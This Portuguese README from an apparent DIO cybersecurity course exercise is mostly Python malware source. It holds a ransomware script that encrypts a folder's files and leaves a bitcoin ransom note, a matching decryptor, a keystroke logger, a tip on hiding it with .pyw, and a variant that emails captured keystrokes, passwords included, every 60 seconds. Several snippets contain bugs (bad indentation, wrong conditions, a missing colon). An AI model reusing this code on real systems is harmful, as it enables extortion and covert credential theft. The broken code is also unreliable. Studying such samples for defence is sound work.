# desafio2-dio
Este projeto foi desenvolvido como parte dos estudos na plataforma DIO, durante o curso de Cibersegurança.

Por meio deste exercício prático, pude aprender um pouco mais sobre o funcionamento de duas ameaças digitais: Ransomware e Keylogger

O Ransomware demonstra como arquivos podem ser criptografados e se tornar inacessíveis sem a chave de recuperação. Já o Keylogger demonstra como as teclas digitadas podem ser registradas, representando um risco à privacidade e à segurança das informações.

Com essa prática, pude compreender melhor os prejuízos que essas ameaças podem causar, tanto para usuários quanto para empresas, reforçando a importância de manter antivírus atualizados, configurar corretamente o firewall e monitorar constantemente os sistemas.

O principal aprendizado foi entender que a segurança digital exige atenção constante, prevenção e conhecimento sobre as ameaças que podem comprometer nossos dados.
Ransoware.py

from cryptography.fernet import Fernet
import os

#1. Gerar um chave de criptografia e salvar
def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

#2. Carregar a chave salva
def carregar_chave():
    return open("chave.key", "rb").read()

#3. Criptografar um único arquivo
def criptografar_arquivo(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

#4. Encontrar arquivo para criptografar
def encontar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista 

#5. Mensagem de resgate
def criar_mensagem_resgate():
    with open("LEIA ISSO.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\n")
        f.write("Envia 1 bitcoin para o endereço x e envie o comprovate!\n")
        f.write("Depois disso voce vai receber o codigo e recuperar os dados!\n")

#6. Execução principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontar_arquivos ("test_files")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    criar_mensagem_resgate()
    print("Ransoware executado! Arquivos criptografados!")

if __name__=="__main__":
main()




Descriptografar.py

from cryptography.fernet import Fernet
import os

def carregar_chave():
    return open("chave.key", "rb").read()

def descriptografar_arquivo(arquivo,chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
        dados_descriptografados = f.decrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_descriptografados)

def encontar_arquivos(diretorio):
    lista = []
    for raiz, _, arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                    lista.append(caminho)
        return lista  

def main():
     chave = carregar_chave()
     arquivos = encontar_arquivos("test_files")
     for arquivo in arquivos:
        descriptografar_arquivo(arquivo, chave)
        print("Arquivos restaurados com sucesso")

if __name__ == "__main__":
    main()

Keylogger

from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        # se for uma tecla "normal" (letra, número, símbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)
    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC]")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}]")

with keyboard.Listener(on_press=on_press) as listener:
listener.join()


Keylogger.pyw O programa continua monitorando as teclas e registrando os dados no log.txt, mas sem deixar o terminal visível.
Importante: .pyw não ativa o segundo plano por conta própria. Ele apenas evita a janela do console. O monitoramento continua acontecendo enquanto o programa estiver em execução.
Isso torna o comportamento menos visível

Obs: esse código tem comportamento de keylogger, pois pode registrar informações digitadas, inclusive senhas
        Keylogger configurações do email

from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""
#Configurações de Email
Email_origem = ***
Email_destino = ****
Senha_email = *****

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = Email_origem
        msg['To']= Email_destino
    try:
        server = smtplib.SMTP()
        server.starttls()
        server.login(Email_origem, Senha_email)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print("Erro ao enviar", e)

    log = ""

    #Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+ key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif keyboard.key.enter:
            log+= "\n"
        elif keyboard.Key.backspace:
            log+="[<]"
        else:
            pass #Ignorar control. shift, etc...
        
        # Inicia o keylogger e o envio automatico

        with keyboard.Listener(on_press=on_press) as listener
            enviar_email()
            listener.join()

Como se proteger:

Mantenha sempre um bom antivírus instalado e atualizado, pois ele ajuda a identificar e bloquear ameaças que possam entrar na sua máquina. Configure corretamente o firewall para aumentar a proteção da rede e monitore constantemente os computadores, seja em casa ou na empresa. Assim, ao identificar qualquer atividade suspeita ou comportamento diferente, será possível agir rapidamente e evitar possíveis problemas de segurança.
